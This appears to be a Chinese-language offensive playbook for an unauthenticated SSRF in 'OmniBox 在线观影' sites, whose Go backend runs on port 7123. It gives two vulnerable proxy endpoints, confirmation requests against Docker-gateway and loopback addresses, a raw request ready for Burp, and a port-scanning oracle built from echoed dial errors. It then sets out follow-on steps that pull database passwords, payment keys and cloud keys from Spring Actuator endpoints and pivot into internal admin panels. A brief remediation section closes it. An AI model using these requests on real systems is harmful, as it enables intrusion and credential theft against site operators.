## 0. 指纹与入口

- 特征：标题含「OmniBox 在线观影」的页面，反代/直出一个 Go 后端的 7123 端口。
- 端点 1（主）：`GET /api/proxy/douban-image?url=<urlencoded>`
- 端点 2（备）：`GET /api/proxy/proxy?url=<urlencoded>`
- 鉴权：无。`GET /api/settings/security` 会回 `{"hasPassword":true,...}`，但上述两个代理端点不校验密码/会话。
- 行为：服务端发起 HTTP GET，把上游 **状态码 + Content-Type + body 原样回显**。没有 content-type 白名单（不是只放 image/*），所以 JSON / Actuator / HTML 文本面全可读。
- 协议：仅 http/https（`file://` 报 `unsupported protocol scheme "file"`）。

## 1. 判据三连

| # | 请求 url 参数 | 观察 | 结论 |
|---|---|---|---|
| 1 | `http://172.17.0.1:8081/actuator/health` | `200`，`application/vnd.spring-boot.actuator.v3+json`，117B | 服务端代发到宿主 docker 网关，文本 JSON 原样回显 → 未鉴权 SSRF 成立 |
| 2 | `http://172.17.0.1:3000/api/server-config` | `200`，`application/json`，113B，含内部服务版本/存储类型 | 可横向读同宿主其它内部 HTTP 服务 |
| 3 | `http://127.0.0.1:3000/favicon.ico`（走 /api/proxy/proxy） | `500`，message 含 `dial tcp 127.0.0.1:3000: connect: connection refused` | Go 拨号错误原文回显 → 端口开放布尔 oracle |

## 2. 原始请求（Burp Repeater 可直接用）

```
GET /api/proxy/douban-image?url=http%3A%2F%2F172.17.0.1%3A8081%2Factuator%2Fhealth HTTP/1.1
Host: <TARGET>:7123
User-Agent: Mozilla/5.0
Accept: */*
Connection: close
```

响应（关键头）：

```
HTTP/1.1 200 OK
Content-Type: application/vnd.spring-boot.actuator.v3+json
Content-Length: 117

{"data":{"groups":["liveness","readiness"],"status":"UP"},"message":"success","status":200,"timestamp":1794530134785}
```

（外层 `data/message/status/timestamp` 是 OmniBox 自己的包装，`data` 内即上游原文——判断上游是否真被请求，看 `data` 的内容形态。）

## 3. 为什么比一般图片代理更值钱

- 无 `image/*` 门禁 → 可读 `/actuator/health`、`/actuator/info`、内部 API 的 JSON 配置、Swagger/OpenAPI、metrics 文本面。
- 回显上游 `Content-Type` → 可区分「上游返回 JSON / HTML / 二进制」。
- 回显 Go 拨号错误原文（`dial tcp <ip>:<port>: connect: connection refused` / `i/o timeout` / `no route to host`）→ 内网存活与端口状态的三态判定（开且 HTTP / 开但非 HTTP / 关）。
- 双端点：主端点被修时换 `/api/proxy/proxy` 复测。

## 4. 顺着往下打（本类站的典型后续）

1. `172.17.0.1` / `172.18.0.1` / `host.docker.internal` 逐一试，确认 docker bridge 网关；再扫 `8080/8081/3000/9090/9200/3306/6379/2375`。
2. 命中 `:8081` 且是 Spring Boot → `/actuator/env`、`/actuator/configprops`、`/actuator/heapdump`、`/actuator/gateway/routes`（若存在）通常能拿到库口令 / 支付网关 key / 云 AK。
3. 命中 3000/8080 的内部业务站 → `/api/server-config`、`/api/config`、`/actuator/*`、`/swagger-ui/index.html`、`/v3/api-docs`。
4. 拿到的内部凭据回打主站后台；必要时用该 SSRF 做「仅内网可访问」的管理面板前置跳板。
5. 与本机同网段的其它端口（宿主上其它容器）同样适用——SSRF 出口就是宿主网络，不受容器端口映射限制。

## 5. 误判与坑

- 本机有系统代理：必须 `curl --noproxy '*'`，否则 200/500 判据不可信。
- `url` 必须整体 URL 编码；用 `-G --data-urlencode 'url=http://...'` 最稳（避免 `&`、`?` 被截断）。
- 上游要鉴权返回 401/403：body 会被原样回显（不是 500），别误判成「无服务」。
- 上游 3xx：可能跟随也可能不跟随，出现 `200` + 空 body 时按重定向处理。
- `file://` / `gopher://` / `dict://` 全部 `unsupported protocol scheme` → 不要在这上面耗时间。
- 拿不到 `172.17.0.1` 时先试 `127.0.0.1:<port>` 确认容器自身端口，再试各 docker 网段网关。

## 6. 修复建议

- 服务端做协议白名单（仅 https）+ 主机/IP 白名单，拒绝私网与回环（127/8、10/8、172.16/12、192.168/16、169.254/16、::1）与云元数据地址。
- 关闭自动跟随重定向或逐跳复检。
- 把 `content-type` 白名单当功能过滤，不当安全边界。
- 代理端点统一加鉴权与限速，错误信息不回显内部拨号细节。